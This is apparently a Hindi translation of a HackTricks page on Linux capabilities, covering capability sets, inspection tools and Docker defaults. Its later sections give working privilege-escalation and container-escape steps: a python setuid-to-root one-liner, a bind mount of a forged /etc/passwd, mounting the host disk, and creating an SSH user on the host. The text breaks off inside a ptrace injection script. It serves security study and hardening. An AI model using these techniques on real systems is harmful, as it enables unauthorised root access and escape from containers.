# <span class="translation-source-anchor" id="linux-capabilities"></span>Linux क्षमताएँ

{{#include ../../banners/hacktricks-training.md}}

Linux क्षमताएँ **रूट विशेषाधिकारों को छोटी, अलग-अलग इकाइयों में बाँटती हैं**, जिससे प्रक्रियाओं को विशेषाधिकारों का एक उपसमुच्चय दिया जा सकता है। इससे अनावश्यक रूप से पूर्ण रूट विशेषाधिकार न देकर जोखिम कम होते हैं।<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="the-problem"></span>समस्या:

- सामान्य उपयोगकर्ताओं के पास रॉ सॉकेट खोलने या 1024 से नीचे के इंटरनेट पोर्ट से जुड़ने जैसे कार्यों के लिए सीमित अनुमतियाँ होती हैं; क्षमताएँ पूर्ण रूट विशेषाधिकार देने के बजाय केवल आवश्यक कार्य की अनुमति दे सकती हैं।<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-sets"></span>क्षमता-समुच्चय:

Linux प्रति थ्रेड ये क्षमता-समुच्चय उपलब्ध कराता है, और जब कोई प्रक्रिया अपनी क्रेडेंशियल बदलती है या कोई फ़ाइल निष्पादित करती है, तो कर्नेल उनकी सीमाएँ लागू करता है।<sup>[[14]](#references)</sup>

1. **विरासत में मिला (CapInh)**:

   - **उद्देश्य**: उन क्षमताओं की पहचान करता है जो `execve()` के बाद अनुमत समुच्चय में शामिल हो सकती हैं, बशर्ते निष्पादित फ़ाइल में उनसे मेल खाने वाली विरासत योग्य फ़ाइल क्षमताएँ हों।
   - **कार्यप्रणाली**: थ्रेड का विरासत योग्य समुच्चय `execve()` के दौरान बना रहता है; यह अपने आप उन क्षमताओं को प्रभावी नहीं बनाता।
   - **प्रतिबंध**: इस समुच्चय में क्षमता जोड़ना अनुमत और बाउंडिंग समुच्चयों से सीमित होता है।<sup>[[14]](#references)</sup>

2. **प्रभावी (CapEff)**:

   - **उद्देश्य**: उन वास्तविक क्षमताओं को दर्शाता है जिनका कोई प्रक्रिया किसी भी समय उपयोग कर रही होती है।
   - **कार्यप्रणाली**: यह क्षमताओं का वह समुच्चय है जिसे कर्नेल विभिन्न कार्यों की अनुमति देने के लिए जाँचता है। फ़ाइलों के लिए, यह समुच्चय एक फ़्लैग हो सकता है, जो बताता है कि फ़ाइल की अनुमत क्षमताओं को प्रभावी माना जाए या नहीं।
   - **महत्त्व**: त्वरित विशेषाधिकार जाँच के लिए प्रभावी समुच्चय अत्यंत महत्त्वपूर्ण है; यह क्षमताओं का सक्रिय समुच्चय है जिसका उपयोग कोई प्रक्रिया कर सकती है।

3. **अनुमत (CapPrm)**:

   - **उद्देश्य**: उन क्षमताओं का अधिकतम समुच्चय निर्धारित करता है जो किसी प्रक्रिया के पास हो सकती हैं।
   - **कार्यप्रणाली**: कोई प्रक्रिया अनुमत समुच्चय से किसी क्षमता को अपने प्रभावी समुच्चय में ला सकती है, जिससे उसे उस क्षमता का उपयोग करने की अनुमति मिलती है। वह अपने अनुमत समुच्चय से क्षमताएँ हटा भी सकती है।
   - **सीमा**: यदि इस समुच्चय से कोई क्षमता हटा दी जाती है, तो आम तौर पर उसे तब तक वापस नहीं पाया जा सकता, जब तक कि उसे प्रदान करने वाली फ़ाइल निष्पादित न की जाए या कोई अन्य विशेषाधिकारयुक्त परिवर्तन न हो।<sup>[[14]](#references)</sup>

4. **बाउंडिंग (CapBnd)**:

   - **उद्देश्य**: `execve()` के दौरान किसी प्रक्रिया द्वारा फ़ाइल से प्राप्त की जा सकने वाली क्षमताओं और उसके विरासत योग्य समुच्चय में जोड़ी जा सकने वाली क्षमताओं को सीमित करता है।
   - **कार्यप्रणाली**: यह समुच्चय `fork()` के दौरान विरासत में मिलता है और `execve()` के दौरान बना रहता है; यदि कॉल करने वाले के पास `CAP_SETPCAP` हो, तो इसमें से क्षमताएँ हटाई जा सकती हैं।
   - **उपयोग का मामला**: इस समुच्चय से अनावश्यक क्षमताएँ हटाने से बाद में विशेषाधिकार प्राप्त करने की संभावना सीमित होती है।<sup>[[14]](#references)</sup>

5. **एम्बिएंट (CapAmb)**:
   - **उद्देश्य**: चयनित क्षमताओं को किसी गैर-विशेषाधिकारयुक्त प्रोग्राम के `execve()` के दौरान अनुमत और प्रभावी बनाए रखता है।
   - **कार्यक्षमता**: जब निष्पादित फ़ाइल विशेषाधिकार-प्राप्त नहीं होती, तो एम्बिएंट क्षमताएँ नए अनुमत और प्रभावी सेटों में जोड़ दी जाती हैं।
   - **प्रतिबंध**: कोई क्षमता तभी एम्बिएंट हो सकती है, जब वह अनुमत और इनहेरिटेबल—दोनों सेटों में मौजूद हो; सेट-यूज़र-ID/सेट-ग्रुप-ID फ़ाइल या क्षमताओं वाली फ़ाइल निष्पादित करने पर एम्बिएंट सेट साफ़ हो जाता है।<sup>[[8]](#references)[[9]](#references)[[14]](#references)</sup>

## <span class="translation-source-anchor" id="processes--binaries-capabilities"></span>प्रक्रियाएँ और बाइनरी क्षमताएँ

### <span class="translation-source-anchor" id="processes-capabilities"></span>प्रक्रियाओं की क्षमताएँ

किसी विशिष्ट प्रक्रिया की क्षमताएँ देखने के लिए /proc डायरेक्टरी में मौजूद **status** फ़ाइल का उपयोग करें। इसमें अधिक विवरण होते हैं, इसलिए आइए इसे केवल Linux क्षमताओं से संबंधित जानकारी तक सीमित रखें।\
ध्यान दें कि सभी चल रही प्रक्रियाओं के लिए क्षमता की जानकारी प्रति थ्रेड रखी जाती है, जबकि फ़ाइल क्षमताएँ `security.capability` विस्तारित विशेषताओं में संग्रहीत होती हैं।<sup>[[14]](#references)[[15]](#references)</sup>

आप क्षमताओं की परिभाषाएँ /usr/include/linux/capability.h में पा सकते हैं

आप वर्तमान प्रक्रिया की क्षमताएँ `cat /proc/self/status` में या `capsh --print` से देख सकते हैं, और अन्य प्रक्रियाओं की क्षमताएँ `/proc/<pid>/status` में देख सकते हैं।<sup>[[15]](#references)[[26]](#references)</sup>

```bash
cat /proc/1234/status | grep Cap
cat /proc/$$/status | grep Cap #This will print the capabilities of the current process
```

अधिकांश सिस्टम पर यह कमांड क्षमताओं की पाँच पंक्तियाँ दिखाएगा।<sup>[[15]](#references)</sup>

- CapInh = विरासत में मिली क्षमताएँ
- CapPrm = अनुमत क्षमताएँ
- CapEff = प्रभावी क्षमताएँ
- CapBnd = बाउंडिंग सेट
- CapAmb = एम्बिएंट क्षमताओं का सेट

```bash
#These are the typical capabilities of a root owned process (all)
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000
```

ये हेक्साडेसिमल संख्याएँ समझ में नहीं आतीं। `capsh` उपयोगिता की मदद से हम इन्हें क्षमता के नामों में डिकोड कर सकते हैं।<sup>[[26]](#references)</sup>

```bash
capsh --decode=0000003fffffffff
0x0000003fffffffff=cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,37
```

अब देखते हैं कि `ping` कौन-सी **क्षमताएँ** इस्तेमाल करता है:

```bash
cat /proc/9491/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000000000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

हालाँकि यह काम करता है, लेकिन एक और आसान तरीका भी है। चल रही प्रक्रिया की क्षमताएँ देखने के लिए, **getpcaps** टूल के बाद उसका प्रक्रिया ID (PID) दें; यह प्रक्रिया ID की सूची भी स्वीकार करता है।<sup>[[22]](#references)</sup>

```bash
getpcaps 1234
```

नेटवर्क की निगरानी के लिए बाइनरी `cap_net_admin` और `cap_net_raw` देने के बाद `tcpdump` की क्षमताएँ देखते हैं (`tcpdump` प्रक्रिया 9562 में चल रहा है)।<sup>[[22]](#references)[[25]](#references)</sup>

```bash
#The following command give tcpdump the needed capabilities to sniff traffic
$ setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump

$ getpcaps 9562
Capabilities for `9562': = cap_net_admin,cap_net_raw+ep

$ cat /proc/9562/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000003000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

$ capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

जैसा कि आप देख सकते हैं, क्षमताएँ किसी प्रक्रिया का निरीक्षण करने के दोनों तरीकों के परिणामों से मेल खाती हैं। `getpcaps` टूल किसी लक्षित प्रक्रिया की क्षमताओं के बारे में पूछताछ करने के लिए libcap का उपयोग करता है और उन्हें पाठ के रूप में दिखाता है; यह एक या अधिक PID स्वीकार करता है।<sup>[[22]](#references)</sup>

### <span class="translation-source-anchor" id="binaries-capabilities"></span>बाइनरी की क्षमताएँ

बाइनरी में फ़ाइल क्षमताएँ हो सकती हैं, जो निष्पादन के दौरान लागू होती हैं। उदाहरण के लिए, `ping` बाइनरी में `cap_net_raw` क्षमता हो सकती है।<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/ping
/usr/bin/ping = cap_net_raw+ep
```

`getcap -r` का उपयोग करके आप **क्षमताओं वाली बाइनरी खोज सकते हैं**।<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="dropping-capabilities-with-capsh"></span>capsh से क्षमताएँ हटाना

यदि हम प्रचलित बाउंडिंग सेट से `CAP_NET_RAW` हटा दें, तो जिस प्रोग्राम को इस क्षमता की ज़रूरत है, वह अब इसका उपयोग नहीं कर पाएगा।<sup>[[26]](#references)</sup>

```bash
capsh --drop=cap_net_raw --print -- -c "tcpdump"
```

_capsh_ के आउटपुट के अलावा, _tcpdump_ कमांड को भी एक त्रुटि देनी चाहिए।

> /bin/bash: /usr/sbin/tcpdump: अनुमति नहीं है

इस त्रुटि से पता चलता है कि बाउंडिंग सेट से `CAP_NET_RAW` हटाए जाने के बाद, `tcpdump` अनुरोधित फ़ाइल क्षमता के साथ निष्पादित नहीं हो सकता।

### <span class="translation-source-anchor" id="remove-capabilities"></span>क्षमताएँ हटाना

आप `setcap -r` से किसी फ़ाइल की क्षमताएँ हटा सकते हैं।<sup>[[25]](#references)</sup>

```bash
setcap -r </path/to/binary>
```

## <span class="translation-source-anchor" id="user-capabilities"></span>उपयोगकर्ता क्षमताएँ

Linux किसी लॉगिन उपयोगकर्ता को सीधे फ़ाइल क्षमताएँ नहीं देता, लेकिन `pam_cap` PAM मॉड्यूल, प्रमाणित सत्रों के लिए `/etc/security/capability.conf` का उपयोग करके इनहेरिट की जा सकने वाली क्षमताएँ सेट कर सकता है।<sup>[[16]](#references)</sup> प्रत्येक प्रविष्टि में अल्पविराम से अलग किए गए क्षमता नामों या संख्याओं को एक या अधिक उपयोगकर्ता नामों से जोड़ा जाता है।<sup>[[17]](#references)</sup>
फ़ाइल का उदाहरण:

```bash
# Simple
cap_sys_ptrace               developer
cap_net_raw                  user1

# Multiple capablities
cap_net_admin,cap_net_raw    jrnetadmin
# Identical, but with numeric values
12,13                        jrnetadmin

# Combining names and numerics
cap_sys_admin,22,25          jrsysadmin
```

## <span class="translation-source-anchor" id="environment-capabilities"></span>पर्यावरण क्षमताएँ

निम्नलिखित प्रोग्राम को संकलित करने से ऐसा वातावरण तैयार करना संभव होता है जो **क्षमताएँ प्रदान करते हुए उसमें बैश शेल शुरू करता है**।<sup>[[14]](#references)</sup>

```c:ambient.c
/*
 * Test program for the ambient capabilities
 *
 * compile using:
 * gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
 * Set effective, inherited and permitted capabilities to the compiled binary
 * sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
 *
 * To get a shell with additional caps that can be inherited do:
 *
 * ./ambient /bin/bash
 */

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <sys/prctl.h>
#include <linux/capability.h>
#include <cap-ng.h>

static void set_ambient_cap(int cap) {
  int rc;
  capng_get_caps_process();
  rc = capng_update(CAPNG_ADD, CAPNG_INHERITABLE, cap);
  if (rc) {
    printf("Cannot add inheritable cap\n");
    exit(2);
  }
  capng_apply(CAPNG_SELECT_CAPS);
  /* Note the two 0s at the end. Kernel checks for these */
  if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, cap, 0, 0)) {
    perror("Cannot set cap");
    exit(1);
  }
}
void usage(const char * me) {
  printf("Usage: %s [-c caps] new-program new-args\n", me);
  exit(1);
}
int default_caplist[] = {
  CAP_NET_RAW,
  CAP_NET_ADMIN,
  CAP_SYS_NICE,
  -1
};
int * get_caplist(const char * arg) {
  int i = 1;
  int * list = NULL;
  char * dup = strdup(arg), * tok;
  for (tok = strtok(dup, ","); tok; tok = strtok(NULL, ",")) {
    list = realloc(list, (i + 1) * sizeof(int));
    if (!list) {
      perror("out of memory");
      exit(1);
    }
    list[i - 1] = atoi(tok);
    list[i] = -1;
    i++;
  }
  return list;
}
int main(int argc, char ** argv) {
  int rc, i, gotcaps = 0;
  int * caplist = NULL;
  int index = 1; // argv index for cmd to start
  if (argc < 2)
    usage(argv[0]);
  if (strcmp(argv[1], "-c") == 0) {
    if (argc <= 3) {
      usage(argv[0]);
    }
    caplist = get_caplist(argv[2]);
    index = 3;
  }
  if (!caplist) {
    caplist = (int * ) default_caplist;
  }
  for (i = 0; caplist[i] != -1; i++) {
    printf("adding %d to ambient list\n", caplist[i]);
    set_ambient_cap(caplist[i]);
  }
  printf("Ambient forking shell\n");
  if (execv(argv[index], argv + index))
    perror("Cannot exec");
  return 0;
}
```

```bash
gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
./ambient /bin/bash
```

**कंपाइल किए गए एम्बिएंट बाइनरी द्वारा निष्पादित बैश** के भीतर, **नई क्षमताएँ** देखी जा सकती हैं (एक सामान्य उपयोगकर्ता के पास “वर्तमान” अनुभाग में कोई क्षमता नहीं होगी)।<sup>[[14]](#references)</sup>

```bash
capsh --print
Current: = cap_net_admin,cap_net_raw,cap_sys_nice+eip
```

> [!CAUTION]
> आप **केवल वही क्षमताएँ जोड़ सकते हैं जो** अनुमत और इनहेरिट की जा सकने वाली—दोनों सेटों में मौजूद हों।<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-awarecapability-dumb-binaries"></span>क्षमता-सजग/क्षमता-अनभिज्ञ बाइनरी

क्षमता-अनभिज्ञ बाइनरी वह प्रोग्राम है जिसमें फ़ाइल क्षमताएँ होती हैं, लेकिन वह उन्हें प्रबंधित करने के लिए libcap का उपयोग नहीं करता। यदि उसका फ़ाइल effective बिट सेट है, तो कर्नेल फ़ाइल की अनुमत क्षमताओं को प्रक्रिया के effective सेट में सक्षम कर देता है; यदि प्रक्रिया को सभी अनुमत क्षमताएँ प्राप्त नहीं हुईं, तो निष्पादन विफल हो सकता है।<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="service-capabilities"></span>सेवा क्षमताएँ

रूट के रूप में चलने वाली सिस्टम सेवा व्यापक क्षमताएँ बनाए रख सकती है, जब तक कि उसका निष्पादन वातावरण उन्हें सीमित न करे। systemd यूनिट में, `User=` सेवा उपयोगकर्ता चुनता है और `AmbientCapabilities=` निष्पादित प्रक्रिया के एम्बिएंट सेट में नामित क्षमताएँ जोड़ता है।<sup>[[18]](#references)</sup>

```bash
[Service]
User=bob
AmbientCapabilities=CAP_NET_BIND_SERVICE
```

## <span class="translation-source-anchor" id="capabilities-in-docker-containers"></span>Docker कंटेनरों में क्षमताएँ

Docker कंटेनर को क्षमताओं के एक डिफ़ॉल्ट सेट के साथ शुरू करता है, जिसे `--cap-add` और `--cap-drop` से बदला जा सकता है; उदाहरण कंटेनर की जाँच `amicontained` से की जा सकती है।<sup>[[19]](#references)[[24]](#references)</sup>

```bash
docker run --rm -it  r.j3ss.co/amicontained bash
Capabilities:
	BOUNDING -> chown dac_override fowner fsetid kill setgid setuid setpcap net_bind_service net_raw sys_chroot mknod audit_write setfcap

# Add a capabilities
docker run --rm -it --cap-add=SYS_ADMIN r.j3ss.co/amicontained bash

# Add all capabilities
docker run --rm -it --cap-add=ALL r.j3ss.co/amicontained bash

# Remove all and add only one
docker run --rm -it  --cap-drop=ALL --cap-add=SYS_PTRACE r.j3ss.co/amicontained bash
```

## <span class="translation-source-anchor" id="privesccontainer-escape"></span>विशेषाधिकार-वृद्धि/कंटेनर से पलायन

क्षमताएँ तब उपयोगी होती हैं जब आप **विशेषाधिकार वाले कार्य करने के बाद अपनी प्रक्रियाओं को सीमित करना चाहते हैं** (उदाहरण के लिए, chroot सेट अप करने और किसी सॉकेट से बाइंड करने के बाद)। हालांकि, उन्हें दुर्भावनापूर्ण कमांड या आर्ग्युमेंट देकर उनका दुरुपयोग किया जा सकता है, जिन्हें फिर रूट के रूप में चलाया जाता है।<sup>[[2]](#references)</sup>

आप `setcap` से प्रोग्रामों पर फ़ाइल क्षमताएँ लागू कर सकते हैं और `getcap` से उनकी जाँच कर सकते हैं।<sup>[[23]](#references)[[25]](#references)</sup>

```bash
#Set Capability
setcap cap_net_raw+ep /sbin/ping

#Get Capability
getcap /sbin/ping
/sbin/ping = cap_net_raw+ep
```

फ़ाइल-कैपेबिलिटी टेक्स्ट में, `+ep` नामित कैपेबिलिटी को प्रभावी और अनुमत सेट में जोड़ता है; `-` चुने गए फ़्लैग हटाता है।<sup>[[21]](#references)</sup>

सिस्टम या फ़ोल्डर में कैपेबिलिटी वाले प्रोग्राम खोजने के लिए, `getcap -r` का उपयोग करें।<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="exploitation-example"></span>एक्सप्लॉइटेशन का उदाहरण

निम्नलिखित उदाहरण में, बाइनरी `/usr/bin/python2.6` को प्रिविलेज एस्केलेशन के प्रति असुरक्षित पाया गया है:

```bash
setcap cap_setuid+ep /usr/bin/python2.7
/usr/bin/python2.7 = cap_setuid+ep

#Exploit
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash");'
```

`tcpdump` को **किसी भी उपयोगकर्ता को पैकेट सूँघने की अनुमति देने** के लिए आवश्यक **कैपेबिलिटी**:

```bash
setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump
getcap /usr/sbin/tcpdump
/usr/sbin/tcpdump = cap_net_admin,cap_net_raw+eip
```

### <span class="translation-source-anchor" id="the-special-case-of-an-omitted-capability-name"></span>कैपेबिलिटी का नाम छोड़ देने का विशेष मामला

libcap के टेक्स्ट फ़ॉर्मैट में, यदि `getcap myelf` से `myelf =ep` रिपोर्ट होता है, तो इसका अर्थ है कि **सभी कैपेबिलिटी** प्रभावी और अनुमत के रूप में चिह्नित हैं; यह चल रही प्रक्रिया के बाउंडिंग सेट, यूज़र नेमस्पेस और अन्य निष्पादन प्रतिबंधों के अधीन है। खाली फ़ाइल कैपेबिलिटी सेट `myelf =` है (जिसमें `e` या `p` नहीं होता); यह उस फ़ाइल से अलग है जिसमें कोई कैपेबिलिटी एट्रिब्यूट न हो। `=ep` फ़ाइल अपने-आप प्रक्रिया के UID को root में नहीं बदलती, लेकिन `CAP_DAC_READ_SEARCH` या `CAP_DAC_OVERRIDE` का उपयोग कर सकने वाला प्रोग्राम ऐसी फ़ाइलें पढ़ सकता है जिन्हें उसकी Unix UID अन्यथा नहीं पढ़ सकती। किसी प्रोग्राम के इनपुट विकल्पों को विशेषाधिकार प्राप्त फ़ाइल-पठन का रास्ता मानने से पहले, वास्तविक निष्पादन योग्य फ़ाइल का मोड, नेमस्पेस और प्रभावी कैपेबिलिटी जाँच लें। libcap का [कैपेबिलिटी टेक्स्ट फ़ॉर्मैट](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html) और [खाली मान का व्यवहार](https://man7.org/linux/man-pages/man8/getcap.8.html) देखें।<sup>[[14]](#references)</sup>

## CAP_SYS_ADMIN

**[`CAP_SYS_ADMIN`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** एक अत्यंत शक्तिशाली Linux कैपेबिलिटी है, जिसे अक्सर इसके व्यापक **प्रशासनिक विशेषाधिकारों**, जैसे डिवाइस माउंट करने या कर्नेल सुविधाओं में बदलाव करने की क्षमता के कारण लगभग root-स्तर के बराबर माना जाता है। हालाँकि संपूर्ण सिस्टम का अनुकरण करने वाले कंटेनरों के लिए यह अनिवार्य है, **`CAP_SYS_ADMIN` गंभीर सुरक्षा चुनौतियाँ पैदा करता है**; विशेषकर कंटेनर वाले परिवेशों में, क्योंकि इससे विशेषाधिकार बढ़ने और सिस्टम से समझौता होने की आशंका रहती है। इसलिए, इसके उपयोग के लिए कड़े सुरक्षा आकलन और सावधानीपूर्वक प्रबंधन आवश्यक हैं, और हमले की सतह को कम करने तथा **न्यूनतम विशेषाधिकार के सिद्धांत** का पालन करने के लिए, ऐप्लिकेशन-विशिष्ट कंटेनरों में इस कैपेबिलिटी को हटाने को प्राथमिकता दी जानी चाहिए।<sup>[[14]](#references)</sup>

नेमस्पेस में जाने के मामलों में, दायरा महत्वपूर्ण है: `setns()` लक्ष्य के स्वामी यूज़र नेमस्पेस के संदर्भ में `CAP_SYS_ADMIN` की जाँच करता है। माउंट नेमस्पेस में प्रवेश करने के लिए कॉलर के यूज़र नेमस्पेस में `CAP_SYS_CHROOT` भी आवश्यक है। इसलिए, केवल निजी रीमैप किए गए यूज़र नेमस्पेस के भीतर मिली कैपेबिलिटी से शुरुआती होस्ट नेमस्पेस में मनमाने ढंग से प्रवेश की अनुमति नहीं मिलती।<sup>[[14]](#references)</sup>

**बाइनरी के साथ उदाहरण**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_admin+ep
```

Python का उपयोग करके, आप संशोधित _passwd_ फ़ाइल को असली _passwd_ फ़ाइल के ऊपर माउंट कर सकते हैं:

```bash
cp /etc/passwd ./ #Create a copy of the passwd file
openssl passwd -1 -salt abc password #Get hash of "password"
vim ./passwd #Change roots passwords of the fake passwd file
```

और अंत में, संशोधित `passwd` फ़ाइल को `/etc/passwd` पर **माउंट** करें:

```python
from ctypes import *
libc = CDLL("libc.so.6")
libc.mount.argtypes = (c_char_p, c_char_p, c_char_p, c_ulong, c_char_p)
MS_BIND = 4096
source = b"/path/to/fake/passwd"
target = b"/etc/passwd"
filesystemtype = b"none"
options = b"rw"
mountflags = MS_BIND
libc.mount(source, target, filesystemtype, mountflags, options)
```

और पासवर्ड "password" का उपयोग करके **root के रूप में `su` कर पाएँगे**।

**परिवेश के साथ उदाहरण (Docker ब्रेकआउट)**

आप Docker कंटेनर के भीतर सक्षम कैपेबिलिटी इस कमांड से जाँच सकते हैं:

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

पिछले आउटपुट में आप देख सकते हैं कि SYS_ADMIN क्षमता सक्षम है।<sup>[[14]](#references)</sup>

- **माउंट**

उपयुक्त डिवाइस और नेमस्पेस तक पहुँच होने पर, इससे Docker कंटेनर **होस्ट डिस्क को माउंट करके उसकी सामग्री तक पहुँच** सकता है। डिवाइस नोड किसी वास्तविक होस्ट डिवाइस का होना चाहिए, डिवाइस cgroup को इसकी अनुमति देनी चाहिए, और ब्लॉक-आधारित फ़ाइल सिस्टम को माउंट करने के लिए शुरुआती यूज़र नेमस्पेस में `CAP_SYS_ADMIN` आवश्यक है।<sup>[[14]](#references)</sup>

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/sda1 # Replace with the validated filesystem partition or LV.
mkdir -p /mnt/host
mount -o ro "${node_root_device}" /mnt/host
cat /mnt/host/etc/hostname
umount /mnt/host
```

- **पूर्ण पहुँच**

पिछली विधि में हम होस्ट डिस्क तक पहुँचने में सफल रहे।\
यदि होस्ट पर **ssh** सर्वर चल रहा है, तो आप **माउंट की गई डिस्क के अंदर एक उपयोगकर्ता बना** सकते हैं और SSH के ज़रिए उस तक पहुँच सकते हैं।<sup>[[14]](#references)</sup>

```bash
#Like in the example before, the first step is to mount the docker host disk
node_root_device=/dev/sda1
mount "${node_root_device}" /mnt/host

#Then, search for open ports inside the docker host
nc -v -n -w2 -z 172.17.0.1 1-65535
(UNKNOWN) [172.17.0.1] 2222 (?) open

#Finally, create a new user inside the docker host and use it to access via SSH
chroot /mnt/host adduser john
ssh john@172.17.0.1 -p 2222
```

`/mnt/host` के अंतर्गत सीधे पढ़ना और लिखना पहले से ही होस्ट फ़ाइल सिस्टम तक पहुँच है। अंतिम `chroot` केवल पाथनेम को सुविधाजनक बनाता है और इसके लिए अतिरिक्त रूप से `CAP_SYS_CHROOT` की आवश्यकता होती है; यही वह चरण नहीं है जो कंटेनर से बाहर निकलने की सुविधा देता है।

## CAP_SYS_PTRACE

`CAP_SYS_PTRACE` के साथ, कोई प्रक्रिया अपने PID नेमस्पेस में दिखाई देने वाली अन्य प्रक्रियाओं का पता लगा सकती है और उनका निरीक्षण कर सकती है। Docker कंटेनर से होस्ट प्रक्रियाओं को लक्षित करने के लिए, होस्ट PID नेमस्पेस को `--pid=host` के साथ साझा करें (या उस नेमस्पेस में शामिल हों जिसमें लक्ष्य मौजूद है)।<sup>[[14]](#references)[[20]](#references)</sup>

**[`CAP_SYS_PTRACE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** `ptrace(2)` द्वारा प्रदान की जाने वाली डिबगिंग और सिस्टम कॉल ट्रेसिंग सुविधाओं, तथा `process_vm_readv(2)` और `process_vm_writev(2)` जैसी क्रॉस-मेमोरी अटैच कॉल का उपयोग करने की क्षमता देता है। हालाँकि यह निदान और निगरानी के लिए उपयोगी है, लेकिन यदि `CAP_SYS_PTRACE` को `ptrace(2)` पर seccomp फ़िल्टर जैसे प्रतिबंधात्मक उपायों के बिना सक्षम किया जाए, तो यह सिस्टम की सुरक्षा को गंभीर रूप से कमज़ोर कर सकता है। विशेष रूप से, इसका इस्तेमाल अन्य सुरक्षा प्रतिबंधों को दरकिनार करने के लिए किया जा सकता है—खास तौर पर seccomp द्वारा लगाए गए प्रतिबंधों को—जैसा कि [इस जैसे अवधारणा-प्रमाण (PoC)](https://gist.github.com/thejh/8346f47e359adecd1d53) से दिखाया गया है।<sup>[[10]](#references)</sup>

**बाइनरी के साथ उदाहरण (python)**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_ptrace+ep
```

```python
import ctypes
import sys
import struct
# Macros defined in <sys/ptrace.h>
# https://code.woboq.org/qt5/include/sys/ptrace.h.html
PTRACE_POKETEXT = 4
PTRACE_GETREGS = 12
PTRACE_SETREGS = 13
PTRACE_ATTACH = 16
PTRACE_DETACH = 17
# Structure defined in <sys/user.h>
# https://code.woboq.org/qt5/include/sys/user.h.html#user_regs_struct
class user_regs_struct(ctypes.Structure):
    _fields_ = [
        ("r15", ctypes.c_ulonglong),
        ("r14", ctypes.c_ulonglong),
        ("r13", ctypes.c_ulonglong),
        ("r12", ctypes.c_ulonglong),
        ("rbp", ctypes.c_ulonglong),
        ("rbx", ctypes.c_ulonglong),
        ("r11", ctypes.c_ulonglong),
        ("r10", ctypes.c_ulonglong),
        ("r9", ctypes.c_ulonglong),
        ("r8", ctypes.c_ulonglong),
        ("rax", ctypes.c_ulonglong),
        ("rcx", ctypes.c_ulonglong),
        ("rdx", ctypes.c_ulonglong),
        ("rsi", ctypes.c_ulonglong),
        ("rdi", ctypes.c_ulonglong),
        ("orig_rax", ctypes.c_ulonglong),
        ("rip", ctypes.c_ulonglong),
        ("cs", ctypes.c_ulonglong),
        ("eflags", ctypes.c_ulonglong),
        ("rsp", ctypes.c_ulonglong),
        ("ss", ctypes.c_ulonglong),
